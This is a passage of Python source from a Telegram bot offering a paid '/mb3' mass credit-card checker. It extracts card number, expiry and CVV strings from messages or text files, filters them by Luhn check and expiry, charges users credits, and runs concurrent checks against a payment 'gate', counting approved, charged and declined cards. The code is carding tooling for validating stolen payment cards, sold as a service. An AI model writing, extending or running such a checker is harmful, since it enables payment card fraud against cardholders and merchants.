            "❌ <b>No cards found.</b>\n\n"
            "• <code>/mb3 cc|mm|yy|cvv</code>\n"
            "• Reply to cards with <code>/mb3</code>\n"
            "• Reply to a .txt file with <code>/mb3</code>\n"
            "• Optional site: <code>/mb3 kaffn8 cc|mm|yy|cvv</code>",
            parse_mode="HTML"
        )
        return

    extracted_cards = extract_cards_from_text(raw_text, site_key)
    if not extracted_cards:
        await message.reply("❌ No valid card formats found.")
        return

    valid_cards = []
    expired_count = 0
    invalid_luhn_count = 0

    for card_string, card_site in extracted_cards:
        if len(valid_cards) >= MAX_VALID_CARDS:
            break
        parts = card_string.split('|')
        if len(parts) != 4:
            continue
        cc, mm, yy, cvv = parts
        if not luhn_check(cc):
            invalid_luhn_count += 1
            continue
        if is_expired(mm, yy):
            expired_count += 1
            continue
        valid_cards.append((card_string, cc, card_site))

    total_cards = len(valid_cards)
    if total_cards == 0:
        filter_info = ""
        if expired_count > 0 or invalid_luhn_count > 0:
            filter_info = f"Filtered {invalid_luhn_count} invalid & {expired_count} expired.\n"
        await message.reply(f"{filter_info}❌ No valid cards to check.", parse_mode="HTML")
        return

    current_credits = await asyncio.to_thread(get_user_credits, user_id)
    needed = total_cards * CREDIT_PER_CARD
    if not is_owner_user(user_id) and (current_credits or 0) < needed:
        await message.reply(
            f"❌ <b>Insufficient Credits</b>\n\n"
            f"You need <b>{needed}</b> credits to check <b>{total_cards}</b> cards.\n"
            f"Your balance: <b>{current_credits}</b> credits.\n\n"
            f"Please add more credits or reduce the number of cards.",
            parse_mode="HTML"
        )
        return

    is_group = message.chat.type in ("group", "supergroup", "channel")

    session_id = "".join(random.choices(string.ascii_uppercase + string.digits, k=8))
    plan_name = await get_user_plan_name(user_id)

    initial_text = (
        f"<a href='https://t.me/btcbuoy'>[᯼]</a> <b>GATE ➵</b> <b>{MASS_GATE_NAME}</b>\n"
        f"━━━━━━━━━━━━━━\n"
        f"      <a href='https://t.me/btcbuoy'>[◈]</a> <b>Status ➵</b> CHECKING... <tg-emoji emoji-id=\"6253754970349243649\">✨</tg-emoji>\n"
        f"      <a href='https://t.me/btcbuoy'>[[]</a> <b>Session ID ➵</b> <code>{session_id}</code>\n"
        f"━━━━━━━━━━━━━━\n"
        f"<b>CHECKED ➵</b> <code>「 0/{total_cards} 」</code>\n"
        f"♘ <b>APPROVED ➵</b> <b>0</b> <tg-emoji emoji-id=\"{CUSTOM_APPROVED_EMOJI_ID}\">✅</tg-emoji>\n"
        f"♞ <b>CHARGED ➵</b> <b>0</b> <tg-emoji emoji-id=\"5427168083074628963\">💎</tg-emoji>\n"
        f"<b>DECLINED ➵</b> <b>0</b> <tg-emoji emoji-id=\"{CUSTOM_DECLINED_EMOJI_ID}\">❌</tg-emoji>\n"
        f"<b>ERROR ➵</b> <b>0</b> <tg-emoji emoji-id=\"6255910249362885846\">⚠️</tg-emoji>\n"
        f"<b>Elapsed ➵</b> <b>0s</b> <tg-emoji emoji-id=\"5258419835922030550\">🕔</tg-emoji>\n"
        f"<b>DEV ➵</b> <a href='https://t.me/btcbuoy'>STARKZ</a> <tg-emoji emoji-id=\"5260681660189408650\">🏆</tg-emoji>"
    )

    initial_buttons = get_result_buttons(session_id, is_running=True)
    progress_msg = await message.reply(
        initial_text,
        parse_mode="HTML",
        reply_markup=initial_buttons,
        disable_web_page_preview=True
    )

    MB3_SESSIONS[session_id] = {
        "session_id": session_id,
        "status": "<b>CHECKING...</b>",
        "chat_id": message.chat.id,
        "user_id": user_id,
        "msg_id": progress_msg.message_id,
        "user_msg_id": message.message_id,
        "total": total_cards,
        "checked": 0,
        "approved": 0,
        "charged": 0,
        "dead": 0,
        "errors": 0,
        "start_time": time.time(),
        "tasks": [],
        "last_text": "",
        "last_update_time": 0,
        "approved_cards": [],
        "charged_cards": [],
        "dead_cards": [],
        "error_cards": [],
        "user_obj": user,
        "plan_name": plan_name,
        "is_group": is_group,
    }

    logging.info(f"🚀 [MB3] Started - {total_cards} cards - User: {user_id} - Group: {is_group}")

    asyncio.create_task(run_mass_checker(bot, session_id, valid_cards, user, plan_name))


async def run_mass_checker(bot: Bot, session_id, cards, user_obj, plan_name):
    session = MB3_SESSIONS.get(session_id)
    if not session:
        return

    sem = asyncio.Semaphore(MAX_CONCURRENCY)

    async def worker(cc_formatted, cc_num, site_key):
        if is_session_stopped(session_id):
            return
        async with sem:
            if is_session_stopped(session_id):
                return
            try:
                await process_single_card(
                    session_id, cc_formatted, cc_num, site_key,
                    session['user_id'], bot, user_obj, plan_name
                )
            except asyncio.CancelledError:
                logging.info(f"🛑 [MB3] Task cancelled: {cc_formatted}")
                raise
            except Exception as e:
                if not is_session_stopped(session_id):
                    logging.error(f"[MB3] Worker error for {cc_formatted}: {e}")

    tasks = []
    for cc_formatted, cc_num, site_key in cards:
        if is_session_stopped(session_id):
            logging.info(f"🛑 [MB3] Stopped creating tasks - {len(tasks)} created")
            break
        task = asyncio.create_task(worker(cc_formatted, cc_num, site_key))
        tasks.append(task)
        session['tasks'].append(task)

    logging.info(f"📋 [MB3] {len(tasks)} tasks created")

    if tasks:
        results = await asyncio.gather(*tasks, return_exceptions=True)
        cancelled = sum(1 for r in results if isinstance(r, asyncio.CancelledError))
        errors = sum(1 for r in results if isinstance(r, Exception) and not isinstance(r, asyncio.CancelledError))
        if cancelled > 0:
            logging.info(f"🛑 [MB3] {cancelled} tasks cancelled")
        if errors > 0:
            logging.error(f"[MB3] {errors} tasks failed with exceptions")

    session = MB3_SESSIONS.get(session_id)
    if session and session['status'] != "<b>STOPPED</b>":
        session['status'] = "<b>SUMMARY</b>"
        session['last_text'] = ""
        await update_progress_message(bot, session_id)
        logging.info(f"✅ [MB3] Completed - A:{session['approved']} C:{session['charged']} D:{session['dead']} E:{session['errors']}")
    elif session and session['status'] == "<b>STOPPED</b>":
        logging.info(f"🛑 [MB3] Stopped - A:{session['approved']} C:{session['charged']} D:{session['dead']} Checked:{session['checked']}")
